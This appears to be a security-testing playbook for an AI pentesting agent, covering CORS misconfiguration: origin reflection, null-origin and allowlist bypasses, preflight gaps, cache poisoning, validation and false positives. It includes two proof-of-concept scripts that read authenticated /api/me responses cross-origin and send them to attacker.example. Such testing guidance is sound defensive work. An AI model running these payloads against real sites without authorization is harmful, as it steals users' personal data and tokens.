---
name: cors-misconfiguration
description: CORS misconfiguration testing covering origin reflection, null origin, regex and suffix bypasses, credentialed reads, preflight gaps, and cache poisoning via missing Vary
---

# CORS Misconfiguration

CORS relaxes the same-origin policy for reads. A misconfiguration matters only when a cross-origin page can **read** a response that carries the victim's authority (cookies, HTTP auth, client certs) or reaches a network position the attacker lacks (intranet, localhost). Reflected headers alone are not a finding; a working cross-origin read of sensitive data is.

## Attack Surface

**Credential Models**
- Cookie sessions (`SameSite=None; Secure` is required for credentialed cross-site fetch in modern browsers)
- HTTP Basic/Digest/NTLM auth, client TLS certificates
- Bearer tokens in headers are not sent ambiently: CORS on bearer-only APIs rarely leads to data theft on its own

**Endpoints**
- Account/profile APIs, `/me`, `/api/user`, settings, billing, API-key or token listing
- CSRF-token endpoints (reading the token defeats CSRF protection)
- GraphQL endpoints, internal admin APIs, health/debug endpoints on internal hosts
- Per-route CORS: frameworks often configure CORS globally but override it per router, gateway, or CDN rule

## Reconnaissance

Send the same authenticated request with varying `Origin` headers and record `Access-Control-Allow-Origin` (ACAO), `Access-Control-Allow-Credentials` (ACAC), `Vary`, and `Access-Control-Expose-Headers`.

```bash
for o in https://evil.example https://target.com.evil.example https://eviltarget.com \
         https://sub.target.com http://target.com null; do
  printf '%-40s ' "$o"
  curl -s -o /dev/null -D - -H "Origin: $o" -b "$COOKIE" https://target.com/api/me \
    | grep -iE '^access-control-allow-(origin|credentials)|^vary' | tr '\r\n' '  '
  echo
done
```

Also test:
- Preflight: `OPTIONS` with `Access-Control-Request-Method: PUT` and `Access-Control-Request-Headers: authorization,x-custom`, compared against the simple-request response
- Different paths, API versions, and error responses (404/500 handlers often use a different middleware stack)
- Both `http://` and `https://` origins, non-default ports, and uppercase hosts

## Key Vulnerabilities

### Arbitrary Origin Reflection with Credentials
- `ACAO: <whatever Origin was sent>` plus `ACAC: true` → any site can read authenticated responses
- `ACAO: *` with `ACAC: true` is rejected by browsers; it is not exploitable as a credentialed read

### `null` Origin Trusted
- `ACAO: null` + `ACAC: true` is exploitable: sandboxed iframes, `data:` URLs, and some redirects send `Origin: null`

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
fetch('https://target.com/api/me',{credentials:'include'})
 .then(r=>r.text()).then(t=>location='https://attacker.example/c?d='+encodeURIComponent(t))
</script>"></iframe>
```

### Broken Allowlist Matching
- **Suffix match:** `endsWith('target.com')` accepts `eviltarget.com`
- **Prefix match:** `startsWith('https://target.com')` accepts `https://target.com.evil.example`
- **Unescaped regex dots:** `^https://app.target.com$` accepts `https://appxtarget.com`
- **Unanchored regex:** `target\.com` accepts `https://target.com.evil.example`
- **Parser differentials:** characters some browsers accept in hostnames (for example `_`, `` ` ``, `}`) can make server-side URL parsing disagree with the browser. Confirm any such bypass in a real browser, not only with curl
- **Scheme ignored:** `http://target.com` trusted on an HTTPS site; a network attacker or any HTTP subdomain can then read data

### Trusted Subdomain Abuse
- Wildcard `*.target.com` trust is only as strong as the weakest subdomain
- Chain with XSS on any subdomain, subdomain takeover (load `subdomain_takeover`), or hosts serving user-controlled content (`*.pages.target.com`)

### Internal Network / Localhost Pivot
- Intranet services with `ACAO: *` and no auth can be read from the victim's browser on the corporate network
- Localhost dev servers and agents (`127.0.0.1:PORT`) with permissive CORS expose local data; Private Network Access preflights mitigate this only in some browsers and contexts

### Preflight Gaps
- Server validates Origin only on `OPTIONS` but not on the actual request, or the reverse
- `Access-Control-Allow-Headers: *` / `Allow-Methods: *` combined with reflection widens which state-changing requests can carry custom headers (relevant when a custom header is the only CSRF defense; load `csrf`)

### Cache Poisoning via Missing `Vary: Origin`
- Reflected ACAO on a cached response without `Vary: Origin` lets one origin's ACAO be served to other origins
- Either an attacker-origin ACAO is cached for everyone, or a legitimate ACAO is served to attacker requests. Load `header_injection` for cache-key analysis

## Exploitation (Proof)

Host the PoC on an origin the target accepts and visit it in an authenticated browser session (use `agent_browser` with a logged-in profile):

```html
<script>
fetch('https://target.com/api/me', {credentials: 'include'})
  .then(r => r.text())
  .then(t => fetch('https://attacker.example/log', {method: 'POST', body: t}));
</script>
```

If you cannot host externally, prove it in the sandbox browser: serve the PoC from a local origin that the allowlist accepts (for example a hostname matching the broken pattern, mapped via `/etc/hosts`), then show the successful read in the console or network log.

## Testing Methodology

1. **Map credentialed endpoints** that return sensitive data or tokens
2. **Probe origins** with the matrix above on each endpoint family, error pages, and API versions
3. **Classify** the accepted origin pattern: any, null, suffix, prefix, regex, scheme-insensitive, or subdomain
4. **Check cookie delivery** cross-site: `SameSite` attribute and browser behavior. No ambient credential means no credentialed read
5. **Build a browser PoC** that reads data cross-origin; curl output alone does not prove exploitability
6. **Check `Vary` and caching** on reflected responses
7. **Chain** with subdomain XSS or takeover if only subdomains are trusted

## Validation

1. A real browser on an attacker-controlled (or allowlist-matching) origin reads an authenticated response body
2. Show the exact accepted `Origin` value and the matching ACAO/ACAC response
3. Show that the data read is sensitive (PII, tokens, CSRF token, API keys) for the victim account
4. For subdomain trust, demonstrate the full chain, not just the trust relationship

## False Positives

- `ACAO: *` without credentials on public, non-sensitive data
- Reflection with `ACAC: true`, but session cookies are `SameSite=Lax/Strict` and no other ambient credential exists
- Bearer-token APIs where the token is not obtainable cross-origin
- ACAO reflected only on `OPTIONS` while the actual response omits it
- Responses that contain no user-specific or sensitive data

## Impact

- Cross-origin theft of PII, API keys, session-bound tokens, CSRF tokens
- Account takeover when readable data includes reset tokens, API keys, or session identifiers
- Intranet data exfiltration through employee browsers

## Pro Tips

1. Test the `/me`-style endpoint first: it is the fastest proof of a credentialed read
2. Always verify cookies are actually sent cross-site before claiming impact
3. Error handlers and legacy API versions often reflect origins when the main app does not
4. In source, search for `origin.endsWith`, `origin.includes`, `new RegExp(` and framework settings such as `allowedOriginPatterns`, `CORS_ORIGIN_REGEX_WHITELIST`, `allow_origin_regex`
5. Severity depends on the data read and the credential model, not on the header itself

## Summary

CORS findings are real only when a hostile origin can read data carrying the victim's authority. Prove it with a browser-executed cross-origin read, classify the broken allowlist pattern, and tie impact to the sensitive data obtained.
